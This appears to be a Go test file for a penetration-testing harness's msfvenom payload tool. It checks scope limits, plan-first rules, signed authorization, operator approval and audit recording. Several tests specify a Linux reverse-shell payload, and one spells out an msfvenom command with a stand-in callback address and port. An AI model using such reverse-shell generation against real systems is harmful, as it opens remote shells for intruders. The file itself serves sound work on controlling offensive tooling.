package builtin

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"errors"
	"os"
	"strings"
	"testing"
	"time"

	"go.uber.org/zap"

	pgdb "tester-harness/internal/database/postgres"
	"tester-harness/internal/events"
	"tester-harness/internal/evidence"
	"tester-harness/internal/mcp"
	"tester-harness/internal/redact"
	"tester-harness/internal/sandbox"
	"tester-harness/internal/toolapi"
)

// payloadCovGate is an execgate.ApprovalGate with a canned answer.
type payloadCovGate struct {
	status    string
	createErr error
	awaitErr  error
}

func (g *payloadCovGate) Create(_ context.Context, _ pgdb.CreateApprovalInput) (pgdb.ApprovalRequest, error) {
	if g.createErr != nil {
		return pgdb.ApprovalRequest{}, g.createErr
	}
	return pgdb.ApprovalRequest{ID: 9001}, nil
}

func (g *payloadCovGate) AwaitDecision(_ context.Context, id int64, _ time.Duration) (pgdb.ApprovalRequest, error) {
	if g.awaitErr != nil {
		return pgdb.ApprovalRequest{}, g.awaitErr
	}
	return pgdb.ApprovalRequest{ID: id, Status: g.status}, nil
}

type payloadCovFixture struct {
	exploitCovFixture
	d    payloadDeps
	venv *exploitCovMSF
}

func newPayloadCovFixture(t *testing.T, withAuth bool) payloadCovFixture {
	t.Helper()
	f := newExploitCovFixture(t, withAuth)
	venom := &exploitCovMSF{text: "\x7fELF-fake-payload-bytes"}
	f.d.server.RegisterTool(toolapi.Tool{Name: "msfvenom", InputSchema: map[string]any{"type": "object"}}, venom.handle)
	d := payloadDeps{
		server: f.d.server, engagements: f.d.engagements, payloads: pgdb.NewPayloadArtifacts(f.pool),
		attempts: f.d.attempts, authz: f.d.authz, approvals: f.d.approvals, evidence: f.d.evidence,
		redactor: f.d.redactor, bus: f.bus, logger: zap.NewNop(), approvalTimeout: 2 * time.Second,
	}
	return payloadCovFixture{exploitCovFixture: f, d: d, venv: venom}
}

func (f payloadCovFixture) gen(t *testing.T, ctx context.Context, args map[string]any) (string, bool) {
	t.Helper()
	res, err := generatePayload(ctx, f.d, args)
	if err != nil {
		t.Fatal(err)
	}
	return res.Content[0].Text, res.IsError
}

func payloadCovArgs(extra map[string]any) map[string]any {
	args := map[string]any{"payload": "linux/x64/shell_reverse_tcp", "format": "elf", "target": "app.example.com", "rationale": "deconfliction test"}
	for k, v := range extra {
		args[k] = v
	}
	return args
}

// plan dry-runs the default payload and returns its plan_attempt_id.
func (f payloadCovFixture) plan(t *testing.T) float64 {
	t.Helper()
	text, isErr := f.gen(t, f.ctx, payloadCovArgs(map[string]any{"dry_run": true, "options": map[string]any{"LHOST": "198.51.100.4", "LPORT": float64(4444), "PASSWORD": "hunter2"}}))
	if isErr || !strings.Contains(text, "PLANNED") || strings.Contains(text, "hunter2") {
		t.Fatalf("plan = %q", text)
	}
	atts, err := f.d.attempts.ListForEngagement(context.Background(), f.engID, 0)
	if err != nil || len(atts) == 0 {
		t.Fatalf("plan attempts = %v %v", atts, err)
	}
	return float64(atts[0].ID)
}

func TestRegisterPayloadToolsAndGuards(t *testing.T) {
	t.Parallel()
	registerPayloadTools(payloadDeps{}) // no server: no-op
	f := newPayloadCovFixture(t, true)
	srv := mcp.NewServer(zap.NewNop())
	d := f.d
	d.server = srv
	registerPayloadTools(d)
	res, _, err := srv.CallTool(f.ctx, toolGeneratePayload, map[string]any{"payload": "p"})
	if err != nil || !res.IsError || !strings.Contains(res.Content[0].Text, "all required") {
		t.Fatalf("missing args = %+v %v", res, err)
	}
	if text, isErr := (payloadCovFixture{}).gen(t, f.ctx, payloadCovArgs(nil)); !isErr || !strings.Contains(text, "requires Postgres") {
		t.Errorf("no stores = %q", text)
	}
	if text, isErr := f.gen(t, context.Background(), payloadCovArgs(nil)); !isErr || !strings.Contains(text, "No active engagement") {
		t.Errorf("unbound = %q", text)
	}
	if text, isErr := f.gen(t, f.ctx, payloadCovArgs(map[string]any{"target": "outside.example.org", "dry_run": true})); !isErr || !strings.Contains(text, "outside the engagement's rules of engagement") {
		t.Errorf("out of scope = %q", text)
	}
}

func TestGeneratePayloadPlanningRules(t *testing.T) {
	t.Parallel()
	f := newPayloadCovFixture(t, true)
	if text, isErr := f.gen(t, f.ctx, payloadCovArgs(map[string]any{"rationale": ""})); !isErr || !strings.Contains(text, "rationale is required") {
		t.Errorf("no rationale = %q", text)
	}
	if text, isErr := f.gen(t, f.ctx, payloadCovArgs(nil)); !isErr || !strings.Contains(text, "nothing is built that was not planned first") {
		t.Errorf("no plan = %q", text)
	}
	noAttempts := f.d
	noAttempts.attempts = nil
	if res, _ := generatePayload(f.ctx, noAttempts, payloadCovArgs(map[string]any{"dry_run": true})); !res.IsError || !strings.Contains(res.Content[0].Text, "exploit-attempt store") {
		t.Errorf("dry run without attempts store = %+v", res)
	}
	f.d.safeMode = true
	if text, isErr := f.gen(t, f.ctx, payloadCovArgs(nil)); isErr || !strings.Contains(text, "PLANNED") {
		t.Errorf("safe mode must plan, got %q", text)
	}
}

func TestVerifyPlanRejections(t *testing.T) {
	t.Parallel()
	f := newPayloadCovFixture(t, true)
	plan := int64(f.plan(t))
	ctx := context.Background()

	if why := verifyPlan(ctx, f.d, plan, f.engID, "linux/x64/shell_reverse_tcp", "APP.example.com "); why != "" {
		t.Errorf("valid plan rejected: %q", why)
	}
	if why := verifyPlan(ctx, payloadDeps{}, plan, f.engID, "p", "t"); !strings.Contains(why, "not configured") {
		t.Errorf("no store = %q", why)
	}
	if why := verifyPlan(ctx, f.d, 987654, f.engID, "p", "t"); !strings.Contains(why, "could not be loaded") {
		t.Errorf("unknown plan = %q", why)
	}
	if why := verifyPlan(ctx, f.d, plan, f.engID+1, "p", "t"); !strings.Contains(why, "different engagement") {
		t.Errorf("foreign engagement = %q", why)
	}
	if why := verifyPlan(ctx, f.d, plan, f.engID, "windows/x64/other", "app.example.com"); !strings.Contains(why, "different payload") {
		t.Errorf("wrong payload = %q", why)
	}
	if why := verifyPlan(ctx, f.d, plan, f.engID, "linux/x64/shell_reverse_tcp", "other.example.com"); !strings.Contains(why, "different asset") {
		t.Errorf("wrong asset = %q", why)
	}
	// An executed attempt is not a plan.
	att, err := f.d.attempts.Record(ctx, pgdb.RecordAttemptInput{
		EngagementID: f.engID, TargetAsset: "app.example.com", Technique: "payload/linux/x64/shell_reverse_tcp@elf",
		Mode: pgdb.AttemptModeExecuted, Outcome: pgdb.OutcomeRefused, FailureCause: "policy", Operator: "operator", PolicyDecision: "test",
	})
	if err != nil {
		t.Fatal(err)
	}
	if why := verifyPlan(ctx, f.d, att.ID, f.engID, "linux/x64/shell_reverse_tcp", "app.example.com"); !strings.Contains(why, "is not a plan") {
		t.Errorf("executed attempt = %q", why)
	}
	if text, isErr := f.gen(t, f.ctx, payloadCovArgs(map[string]any{"plan_attempt_id": float64(987654)})); !isErr || !strings.Contains(text, "could not be loaded") {
		t.Errorf("build with bad plan = %q", text)
	}
}

func TestGeneratePayloadBuildRefusals(t *testing.T) {
	t.Parallel()
	f := newPayloadCovFixture(t, true)
	plan := f.plan(t)
	build := payloadCovArgs(map[string]any{"plan_attempt_id": plan, "options": map[string]any{"LHOST": "198.51.100.4"}})

	// No approval queue configured.
	f.d.approvals = nil
	if text, isErr := f.gen(t, f.ctx, build); !isErr || !strings.Contains(text, "no approval queue") {
		t.Errorf("no queue = %q", text)
	}
	for status, want := range map[string]string{
		pgdb.ApprovalDenied:  "the operator denied approval request",
		pgdb.ApprovalExpired: "was not answered",
	} {
		f.d.approvals = &payloadCovGate{status: status}
		if text, isErr := f.gen(t, f.ctx, build); !isErr || !strings.Contains(text, want) {
			t.Errorf("%s = %q", status, text)
		}
	}
	f.d.approvals = &payloadCovGate{createErr: errors.New("queue offline")}
	if text, isErr := f.gen(t, f.ctx, build); !isErr || !strings.Contains(text, "could not be recorded (queue offline)") {
		t.Errorf("create error = %q", text)
	}
	f.d.approvals = &payloadCovGate{awaitErr: errors.New("poll failed")}
	if text, isErr := f.gen(t, f.ctx, build); !isErr || !strings.Contains(text, "could not be resolved (poll failed)") {
		t.Errorf("await error = %q", text)
	}
	if len(f.venv.calls) != 0 {
		t.Error("a refused payload reached the generator")
	}

	// No authorization: refused before any approval is requested.
	bare := newPayloadCovFixture(t, false)
	bare.d.approvals = &payloadCovGate{status: pgdb.ApprovalApproved}
	bplan := bare.plan(t)
	if text, isErr := bare.gen(t, bare.ctx, payloadCovArgs(map[string]any{"plan_attempt_id": bplan})); !isErr || !strings.Contains(text, "cites no signed client authorization") {
		t.Errorf("no authorization = %q", text)
	}
}

func TestGeneratePayloadBuildsWithOperatorApproval(t *testing.T) {
	t.Parallel()
	f := newPayloadCovFixture(t, true)
	plan := f.plan(t)
	build := payloadCovArgs(map[string]any{"plan_attempt_id": plan, "options": map[string]any{"LHOST": "198.51.100.4", "LPORT": float64(4444)}})

	// Generator failure after approval is refused and recorded.
	decided := operatorDecides(t, f.d.approvals.(*pgdb.Approvals), f.engID, true)
	f.venv.isError, f.venv.text = true, "msfvenom: invalid payload"
	if text, isErr := f.gen(t, f.ctx, build); !isErr || !strings.Contains(text, "Payload generation FAILED") || !strings.Contains(text, "invalid payload") {
		t.Errorf("generator failure = %q", text)
	}
	<-decided
	f.venv.isError, f.venv.err = false, errors.New("transport down")
	decided = operatorDecides(t, f.d.approvals.(*pgdb.Approvals), f.engID, true)
	if text, isErr := f.gen(t, f.ctx, build); !isErr || !strings.Contains(text, "transport down") {
		t.Errorf("generator call error = %q", text)
	}
	<-decided

	// Operator denies: refused.
	f.venv.err = nil
	decided = operatorDecides(t, f.d.approvals.(*pgdb.Approvals), f.engID, false)
	if text, isErr := f.gen(t, f.ctx, build); !isErr || !strings.Contains(text, "the operator denied") {
		t.Errorf("denied = %q", text)
	}
	<-decided

	// Approved: built, stored and announced.
	f.venv.text = "\x7fELF-fake-payload-bytes"
	decided = operatorDecides(t, f.d.approvals.(*pgdb.Approvals), f.engID, true)
	text, isErr := f.gen(t, f.ctx, build)
	if isErr || !strings.Contains(text, "Payload #") || !strings.Contains(text, "sha256:") {
		t.Fatalf("approved build = %q (err=%v)", text, isErr)
	}
	<-decided
	var announced bool
	for _, ev := range f.bus.events {
		if ev.Type == events.TypePayloadGenerated {
			announced = true
		}
	}
	if !announced {
		t.Error("no payload_generated event was published")
	}
	last := f.venv.calls[len(f.venv.calls)-1]
	got, _ := last["additional_args"].(string)
	prefix := "-p linux/x64/shell_reverse_tcp -f elf LHOST=198.51.100.4 LPORT=4444 -o /tmp/"
	if !strings.HasPrefix(got, prefix) || !strings.Contains(got, "-payload-") || strings.Contains(got, "harness-payload") {
		t.Fatalf("msfvenom args = %q, want the generator writing to a random, non-fixed temp file", got)
	}
	// The digest is over the exact bytes the generator wrote, and the file is
	// gone from the sandbox afterwards.
	if _, err := os.Stat(got[strings.Index(got, "-o ")+3:]); err == nil {
		t.Error("the artifact file must be removed after it is read back")
	}
	sum := sha256.Sum256([]byte("\x7fELF-fake-payload-bytes"))
	rows, err := f.d.payloads.ListForEngagement(context.Background(), f.engID, 10)
	if err != nil {
		t.Fatal(err)
	}
	var built pgdb.PayloadArtifact
	for _, r := range rows {
		if r.Built() {
			built = r
		}
	}
	if built.ArtifactSHA256 != hex.EncodeToString(sum[:]) || built.DigestBasis != "artifact" {
		t.Errorf("built row = sha %s basis %q, want the artifact's own digest", built.ArtifactSHA256, built.DigestBasis)
	}
}

func TestGeneratePayloadScopeDryRunAndUnrecordedBuild(t *testing.T) {
	t.Parallel()
	f := newPayloadCovFixture(t, true)
	plan := f.plan(t)
	// A scope that only allows dry runs plans even without the flag.
	dry, err := sandbox.BindEngagement(context.Background(), f.engID, "", "app.example.com", []byte(`{"hostnames":["app.example.com"],"dry_run":true}`), sandbox.EngagementState{})
	if err != nil {
		t.Fatal(err)
	}
	if text, isErr := f.gen(t, dry, payloadCovArgs(nil)); isErr || !strings.Contains(text, "PLANNED") {
		t.Errorf("scope dry_run = %q", text)
	}

	// An approval id the store does not know cannot be recorded: the build is reported as unaccounted for.
	f.d.approvals = &payloadCovGate{status: pgdb.ApprovalApproved}
	text, isErr := f.gen(t, f.ctx, payloadCovArgs(map[string]any{"plan_attempt_id": plan}))
	if !isErr || !strings.Contains(text, "could NOT be recorded") || !strings.Contains(text, "sha256") {
		t.Errorf("unrecorded build = %q", text)
	}
}

func TestPayloadRecorderWithoutLogger(t *testing.T) {
	t.Parallel()
	f := newPayloadCovFixture(t, true)
	rec := payloadRecorder{store: f.d.payloads, engID: f.engID + 9999, target: "t", payload: "p", format: "f"}
	if _, err := rec.record(context.Background(), pgdb.PayloadRefused, "x", nil); err == nil {
		t.Error("recording against a missing engagement should fail")
	}
}

// Nothing is recorded as generated unless the exact artifact is read back and
// stored whole.
func TestGeneratePayloadRefusesAnArtifactItCannotIdentify(t *testing.T) {
	t.Parallel()
	for name, tc := range map[string]struct {
		text   string
		maxCap int64
		want   string
	}{
		"empty artifact": {text: "", want: "could not be read back"},
		"over the cap":   {text: strings.Repeat("A", 64), maxCap: 16, want: "larger than the evidence size cap"},
	} {
		f := newPayloadCovFixture(t, true)
		if tc.maxCap > 0 {
			small, err := evidence.New(t.TempDir(), tc.maxCap, redact.New(nil), zap.NewNop())
			if err != nil {
				t.Fatal(err)
			}
			f.d.evidence = small
		}
		plan := f.plan(t)
		f.venv.text = tc.text
		decided := operatorDecides(t, f.d.approvals.(*pgdb.Approvals), f.engID, true)
		text, isErr := f.gen(t, f.ctx, payloadCovArgs(map[string]any{"plan_attempt_id": plan,
			"options": map[string]any{"LHOST": "198.51.100.4", "LPORT": float64(4444)}}))
		<-decided
		if !isErr || !strings.Contains(text, tc.want) {
			t.Errorf("%s: %q, want a refusal saying %q", name, text, tc.want)
		}
		for _, r := range f.payloadRows(t) {
			if r.Built() {
				t.Errorf("%s: a build that was refused is recorded as generated: %+v", name, r)
			}
		}
	}
}

func (f payloadCovFixture) payloadRows(t *testing.T) []pgdb.PayloadArtifact {
	t.Helper()
	rows, err := f.d.payloads.ListForEngagement(context.Background(), f.engID, 50)
	if err != nil {
		t.Fatal(err)
	}
	return rows
}
